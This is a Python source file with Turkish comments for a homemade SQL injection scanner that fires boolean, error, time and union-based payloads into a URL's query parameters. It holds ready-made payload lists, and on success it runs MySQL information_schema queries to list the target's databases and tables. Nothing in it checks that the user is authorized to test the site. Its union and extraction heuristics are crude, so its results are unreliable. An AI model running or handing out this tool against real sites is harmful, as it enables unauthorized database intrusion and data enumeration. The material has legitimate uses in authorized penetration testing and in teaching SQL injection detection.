"""
Basit SQL Injection Scanner
SQLMap olmadan kendi injection test motorumuz
"""
import requests
import re
import time
import logging
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

logger = logging.getLogger(__name__)

class SQLiScanner:
    """Basit SQL Injection Scanner"""
    
    def __init__(self):
        self.timeout = 10
        self.user_agent = 'Mozilla/5.0 (Android; SQLi Scanner)'
        
        # Temel SQL injection payloadları
        self.payloads = [
            # Boolean-based
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "\" OR \"1\"=\"1",
            "' OR 1=1 --",
            "\" OR 1=1 --",
            
            # Error-based
            "'",
            "''",
            "'\"",
            "' AND 1=0 UNION ALL SELECT NULL--",
            
            # Time-based
            "' AND SLEEP(5)--",
            "' WAITFOR DELAY '0:0:5'--",
            
            # Union-based
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
        ]
        
        # Database extraction payloadları
        self.db_payloads = {
            'mysql': [
                "' UNION SELECT schema_name FROM information_schema.schemata--",
                "' UNION SELECT table_name FROM information_schema.tables--",
                "' UNION SELECT column_name FROM information_schema.columns--",
            ],
            'postgresql': [
                "' UNION SELECT datname FROM pg_database--",
                "' UNION SELECT tablename FROM pg_tables--",
            ],
            'mssql': [
                "' UNION SELECT name FROM sys.databases--",
                "' UNION SELECT name FROM sys.tables--",
            ]
        }
        
        # Hata mesajları - SQL hatası tespiti için
        self.error_patterns = [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"Driver.*SQL.*Server",
            r"OLE DB.*SQL Server",
            r"SQL Server.*Driver",
            r"Warning.*mssql_",
            r"Microsoft SQL Native Client error",
            r"ODBC SQL Server Driver",
            r"SQLServer JDBC Driver",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*oci_",
            r"Warning.*ora_",
        ]
    
    def test_url(self, url):
        """
        URL'yi SQL injection için test et
        
        Returns:
            dict: {
                'vulnerable': bool,
                'vulnerabilities': list,
                'databases': list,
                'tables': list
            }
        """
        logger.info(f"Testing URL: {url}")
        
        results = {
            'vulnerable': False,
            'vulnerabilities': [],
            'databases': [],
            'tables': [],
            'test_count': 0,
            'duration': 0
        }
        
        start_time = time.time()
        
        try:
            # Parse URL
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return {
                    'error': 'URL parametresi bulunamadı',
                    'vulnerable': False
                }
            
            # Her parametre için test yap
            for param_name in params.keys():
                logger.info(f"Testing parameter: {param_name}")
                
                # Boolean-based test
                vuln = self._test_boolean_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                # Error-based test
                vuln = self._test_error_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                # Union-based test
                vuln = self._test_union_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    
                    # Eğer union-based çalışıyorsa database bilgilerini al
                    dbs = self._extract_databases(url, param_name)
                    if dbs:
                        results['databases'] = dbs
                    
                    tables = self._extract_tables(url, param_name)
                    if tables:
                        results['tables'] = tables
                
                results['test_count'] += len(self.payloads)
            
            results['duration'] = time.time() - start_time
            return results
            
        except Exception as e:
            logger.error(f"Test error: {e}")
            return {
                'error': str(e),
                'vulnerable': False,
                'duration': time.time() - start_time
            }
    
    def _test_boolean_based(self, url, param_name):
        """Boolean-based SQL injection test"""
        try:
            # Normal istek
            normal_response = requests.get(url, timeout=self.timeout)
            normal_length = len(normal_response.content)
            
            # True payload
            true_payload = "' OR '1'='1"
            test_url = self._inject_payload(url, param_name, true_payload)
            true_response = requests.get(test_url, timeout=self.timeout)
            
            # False payload
            false_payload = "' AND '1'='0"
            test_url = self._inject_payload(url, param_name, false_payload)
            false_response = requests.get(test_url, timeout=self.timeout)
            
            # Eğer true/false sonuçları farklıysa zafiyet var
            if len(true_response.content) != len(false_response.content):
                return {
                    'type': 'Boolean-based',
                    'parameter': param_name,
                    'payload': true_payload,
                    'confidence': 'High'
                }
        except:
            pass
        
        return None
    
    def _test_error_based(self, url, param_name):
        """Error-based SQL injection test"""
        try:
            for payload in ["'", "''", "'\"\"'"]:
                test_url = self._inject_payload(url, param_name, payload)
                response = requests.get(test_url, timeout=self.timeout)
                
                # Hata mesajı var mı kontrol et
                for pattern in self.error_patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        return {
                            'type': 'Error-based',
                            'parameter': param_name,
                            'payload': payload,
                            'confidence': 'High',
                            'error': re.search(pattern, response.text, re.IGNORECASE).group(0)
                        }
        except:
            pass
        
        return None
    
    def _test_union_based(self, url, param_name):
        """Union-based SQL injection test"""
        try:
            # Sütun sayısını bul (1-10 arası)
            for col_count in range(1, 11):
                nulls = ','.join(['NULL'] * col_count)
                payload = f"' UNION SELECT {nulls}--"
                test_url = self._inject_payload(url, param_name, payload)
                
                response = requests.get(test_url, timeout=self.timeout)
                
                # Eğer hata yoksa doğru sütun sayısı bu
                if response.status_code == 200 and 'error' not in response.text.lower():
                    return {
                        'type': 'Union-based',
                        'parameter': param_name,
                        'payload': payload,
                        'confidence': 'High',
                        'columns': col_count
                    }
        except:
            pass
        
        return None
    
    def _extract_databases(self, url, param_name):
        """Database isimlerini çıkar"""
        databases = []
        
        try:
            # MySQL için
            payload = "' UNION SELECT schema_name,NULL FROM information_schema.schemata--"
            test_url = self._inject_payload(url, param_name, payload)
            response = requests.get(test_url, timeout=self.timeout)
            
            # HTML'den database isimlerini çıkar
            db_pattern = r'[a-zA-Z0-9_]+'
            matches = re.findall(db_pattern, response.text)
            
            # Yaygın database isimleri
            for match in matches:
                if match.lower() in ['information_schema', 'mysql', 'performance_schema', 'sys']:
                    continue
                if len(match) > 2 and match not in databases:
                    databases.append(match)
            
            return databases[:10]  # İlk 10 database
            
        except:
            return []
    
    def _extract_tables(self, url, param_name):
        """Table isimlerini çıkar"""
        tables = []
        
        try:
            # MySQL için
            payload = "' UNION SELECT table_name,NULL FROM information_schema.tables--"
            test_url = self._inject_payload(url, param_name, payload)
            response = requests.get(test_url, timeout=self.timeout)
            
            # HTML'den table isimlerini çıkar
            table_pattern = r'[a-zA-Z0-9_]+'
            matches = re.findall(table_pattern, response.text)
            
            for match in matches:
                if len(match) > 2 and match not in tables:
                    tables.append(match)
            
            return tables[:20]  # İlk 20 table
            
        except:
            return []
    
    def _inject_payload(self, url, param_name, payload):
        """Payload'ı URL'ye enjekte et"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        # Parametreyi değiştir
        if param_name in params:
            params[param_name] = [payload]
        
        # URL'yi yeniden oluştur
        new_query = urlencode(params, doseq=True)
        new_url = urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
        
        return new_url
